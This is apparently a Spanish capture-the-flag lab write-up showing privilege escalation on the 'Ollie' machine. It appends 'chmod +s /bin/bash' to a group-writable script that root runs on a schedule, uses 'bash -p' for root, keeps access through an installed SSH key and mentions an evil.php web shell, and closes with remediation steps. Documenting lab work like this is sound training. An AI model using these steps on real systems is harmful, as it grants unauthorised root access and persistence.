# Escalada a root — LAB-025 Ollie

## Comprobar binarios y capacidades

Desde la ejecución web como www-data se revisaron los binarios SUID:

~~~bash
find / -type f -perm -4000 2>/dev/null
~~~

La lista incluía los binarios estándar de Ubuntu y pkexec. La versión instalada era:

~~~text
policykit-1 0.105-26ubuntu1.3
~~~

Ubuntu 20.04 corrigió CVE-2021-4034 en 0.105-26ubuntu1.2; por tanto, la versión observada no era vulnerable a PwnKit. Referencia del proveedor: https://ubuntu.com/security/CVE-2021-4034

También se enumeraron capacidades:

~~~bash
getcap -r / 2>/dev/null
~~~

Solo se observaron capacidades habituales de red como cap_net_raw en ping y traceroute. No apareció feroxbuster con cap_setuid.

## Script root modificable por ollie

La salida de permisos fue:

~~~text
-rwxrw-r-- 1 root ollie 30 Feb 12 2022 /usr/bin/feedme
~~~

La primera columna significa que el archivo lo puede leer y ejecutar root; el grupo ollie tiene lectura, escritura y ejecución. El contenido original era un script Bash corto y un comentario. La tarea del laboratorio ejecuta este archivo como root de forma periódica. La ejecución root quedó confirmada porque la instrucción añadida cambió los permisos de /bin/bash a SUID y posteriormente un proceso iniciado por ollie conservó euid 0.

Se añadió esta línea como ollie:

~~~bash
echo chmod +s /bin/bash >> /usr/bin/feedme
~~~

Tras la ejecución privilegiada:

~~~text
-rwsr-sr-x 1 root root ... /bin/bash
~~~

El usuario ollie inició Bash en modo privilegiado:

~~~bash
/bin/bash -p
~~~

El parámetro -p evita que Bash descarte el identificador de usuario efectivo elevado. El comando id mostró uid real 1000(ollie) y euid 0(root); whoami devolvió root.

## Conservar una consola interactiva

La shell web permitió ejecutar comandos, pero el callback TCP al equipo atacante no llegó a conectar. El servidor SSH rechazaba contraseña y aceptaba claves públicas. Se generó una clave Ed25519 temporal y se instaló solo la clave pública en la cuenta ollie. Después se forzó una TTY:

~~~bash
ssh -tt -i /tmp/ollie-thm-20261202 -o IdentitiesOnly=yes ollie@10.66.155.193 '/bin/bash -p -i'
~~~

La sesión mostró bash-5.0# y confirmó:

~~~text
uid=1000(ollie) gid=1000(ollie) euid=0(root) egid=0(root)
whoami
root
~~~

La clave privada y los valores de las banderas no están en este repositorio.

## Qué debía corregirse en el servidor

- Quitar escritura del grupo ollie sobre /usr/bin/feedme.
- Si feedme debe existir, proteger su contenido y ejecutar tareas con permisos mínimos.
- Evitar que el script root active capacidades o bits SUID en binarios del sistema.
- Auditar cambios sobre /bin/bash y revisar los trabajos cron y sus propietarios.
- Retirar la clave temporal de authorized_keys después de la práctica.
- Eliminar evil.php y devolver feedme y /bin/bash a su estado original al limpiar la instancia.
